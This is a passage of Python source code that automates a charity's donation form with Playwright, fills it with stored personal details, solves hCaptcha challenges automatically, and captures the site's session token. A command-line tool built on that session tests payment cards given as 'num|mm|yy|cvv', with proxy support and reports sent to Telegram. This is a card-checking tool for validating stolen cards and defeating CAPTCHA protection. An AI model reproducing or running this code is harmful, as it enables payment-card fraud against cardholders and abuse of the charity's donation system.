                addr = self.person["address"][0]
                await fill_by_label("Address line one", addr["address_line_one"])
                await fill_by_label("Address line two", addr.get("address_line_two", ""))
                await fill_by_label("Address line three", addr.get("address_line_three", ""))
                await fill_by_label("City", addr["city"])
                await fill_by_label("Postcode", addr["postal_code"])

                # 9. Country + State
                await select_mui_dropdown("Country", "United States")
                await select_mui_dropdown("State", "California")

                # 10. Do not contact
                try:
                    all_cbs = page.locator('input[type="checkbox"]')
                    cb_count = await all_cbs.count()
                    if cb_count > 0:
                        last_cb = all_cbs.nth(cb_count - 1)
                        if await last_cb.count() > 0:
                            try:
                                checked = await last_cb.is_checked()
                            except Exception:
                                checked = False
                            if not checked:
                                await last_cb.scroll_into_view_if_needed()
                                try:
                                    await last_cb.click(force=True)
                                except Exception:
                                    await last_cb.click()
                                self._log("Do not contact clicked")
                except Exception as e:
                    self._log(f"DNC err: {e}")

                await page.wait_for_timeout(800)

                # 11. Submit
                await click_text("COMPLETE MY DONATION")
                self._log("submitted, waiting for /portal or hCaptcha...")

                # 12. حل hCaptcha لو ظهر
                for cap_attempt in range(3):
                    await page.wait_for_timeout(2000)
                    if captured["jwt"]:
                        break
                    try:
                        challenge_frame = await _challenge_frame(page)
                    except Exception:
                        challenge_frame = None
                    if challenge_frame is not None:
                        self._log(f"[captcha attempt {cap_attempt+1}] hCaptcha challenge detected")
                        solved = await solve_hcaptcha_async(page, max_rounds=5, auto_open=True)
                        if solved:
                            self._log("hCaptcha solved, re-clicking submit...")
                            await click_text("COMPLETE MY DONATION")
                            await page.wait_for_timeout(2000)
                        else:
                            self._log("hCaptcha failed, retrying after delay...")
                            await page.wait_for_timeout(3000)
                    else:
                        if captured["jwt"]:
                            break
                        await page.wait_for_timeout(1000)

                # 13. انتظر /portal — 9 دقايق
                max_wait = 9 * 60
                waited = 0
                shot_at = {60, 180, 360, 500}
                shot_taken = set()
                while waited < max_wait:
                    await page.wait_for_timeout(1000)
                    waited += 1
                    if captured["jwt"] and captured["submission_id"]:
                        self._log(f"✓ /portal captured after {waited}s")
                        break
                    if waited in shot_at and waited not in shot_taken:
                        await self._shot(page, f"wait_{waited}s")
                        shot_taken.add(waited)
                    if waited % 60 == 0 and not captured["jwt"]:
                        try:
                            cf = await _challenge_frame(page)
                        except Exception:
                            cf = None
                        if cf is not None:
                            self._log(f"hCaptcha reappeared at {waited}s, solving...")
                            await solve_hcaptcha_async(page, max_rounds=3, auto_open=True)
                            await click_text("COMPLETE MY DONATION")
                    if waited % 60 == 0:
                        self._log(f"still waiting {waited}s / {max_wait}s")

                # 14. انتظر response — 9 دقايق
                if captured["jwt"] and not portal_responses:
                    self._log("waiting for /portal response (up to 9 min)...")
                    for i in range(540):
                        await page.wait_for_timeout(1000)
                        if portal_responses:
                            break
                        if i % 60 == 0 and i > 0:
                            self._log(f"response wait: {i}s")
                    if not portal_responses:
                        await self._shot(page, "no_response_after_9min")

                if not captured["jwt"]:
                    await self._shot(page, "no_portal_request")
                    await self._dump_page_to_tg(page, "no_portal_request")

            finally:
                try:
                    await browser.close()
                except Exception:
                    pass

        if not captured["jwt"] and portal_requests:
            try:
                j = json.loads(portal_requests[0])
                captured["jwt"] = j.get("token")
                captured["submission_id"] = j.get("id")
                captured["hcaptcha_token"] = j.get("hcaptcha_token")
                captured["fingerprint"] = j.get("fingerprint")
            except Exception:
                pass

        if not captured["jwt"]:
            raise RuntimeError(
                "Beacon session build failed: no /portal request captured. "
                "Check screenshots + dump JSON on Telegram."
            )

        session = BeaconSession(
            jwt=captured["jwt"],
            submission_id=captured["submission_id"],
            hcaptcha_token=captured["hcaptcha_token"],
            fingerprint=captured["fingerprint"],
            person=self.person,
            donation=self.donation,
        )
        self._log(f"✓ session built: sub={session.submission_id}, exp={session.jwt_exp}")

        if portal_responses:
            resp = portal_responses[-1]
            self._log(f"portal response: status={resp['status']} body={resp['body'][:300]}")

        return session


# ═══════════════════ SESSION MANAGER ═══════════════════
class SessionManager:
    def __init__(self, session_file=SESSION_FILE, debug=True, proxy=None):
        self.file = session_file
        self.debug = debug
        self.proxy = proxy
        self.session: BeaconSession | None = None
        self._load()

    def _load(self):
        if os.path.exists(self.file):
            try:
                d = json.load(open(self.file))
                s = BeaconSession.from_dict(d)
                if s.jwt_valid() and s.captcha_valid():
                    self.session = s
                    print(f"[J] loaded session: sub={s.submission_id}, exp={s.jwt_exp}")
            except Exception as e:
                if self.debug:
                    print(f"[J] load session fail: {e}")

    def _save(self):
        if self.session:
            with open(self.file, "w") as f:
                json.dump(self.session.to_dict(), f, indent=2)

    def is_valid(self) -> bool:
        return bool(self.session and self.session.jwt_valid() and self.session.captcha_valid())

    async def ensure(self, force_rebuild=False) -> BeaconSession:
        if not force_rebuild and self.is_valid():
            return self.session
        builder = BeaconSessionBuilder(debug=self.debug, proxy=self.proxy)
        self.session = await builder.build()
        self._save()
        return self.session

    def invalidate(self):
        self.session = None
        try:
            if os.path.exists(self.file):
                os.remove(self.file)
        except Exception:
            pass


# ═══════════════════ TOP-LEVEL API ═══════════════════
async def beacon_check_card(card_input: str, manager: SessionManager,
                            proxy: str = None) -> dict:
    try:
        session = await manager.ensure()
    except Exception as e:
        return {"status": "ERROR", "message": f"SESSION_BUILD_FAIL: {e}",
                "card": card_input, "elapsed": 0}
    checker = BeaconChecker(session, proxy=proxy)
    result = checker.check_card(card_input)
    if result.get("message") in ("SESSION_EXPIRED_JWT", "SESSION_EXPIRED_CAPTCHA"):
        manager.invalidate()
        try:
            session = await manager.ensure(force_rebuild=True)
            checker = BeaconChecker(session, proxy=proxy)
            result = checker.check_card(card_input)
        except Exception as e:
            return {"status": "ERROR", "message": f"SESSION_REBUILD_FAIL: {e}",
                    "card": card_input, "elapsed": 0}
    return result


# ═══════════════════ CLI ═══════════════════
async def _cli():
    ap = argparse.ArgumentParser()
    ap.add_argument("--card", help="num|mm|yy|cvv")
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--debug", action="store_true")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--fresh", action="store_true")
    args = ap.parse_args()

    mgr = SessionManager(debug=args.debug, proxy=args.proxy)
    if args.fresh:
        mgr.invalidate()

    if args.build:
        print("[J] building session...")
        s = await mgr.ensure(force_rebuild=True)
        print(f"[J] ✓ session OK: submission_id={s.submission_id}, jwt_exp={s.jwt_exp}")
        return

    if args.card:
        print(f"[J] checking {args.card} ...")
        r = await beacon_check_card(args.card, mgr, proxy=args.proxy)
        print(json.dumps(r, indent=2, ensure_ascii=False))
        return

    print("[J] use --build or --card")


if __name__ == "__main__":
    asyncio.run(_cli())
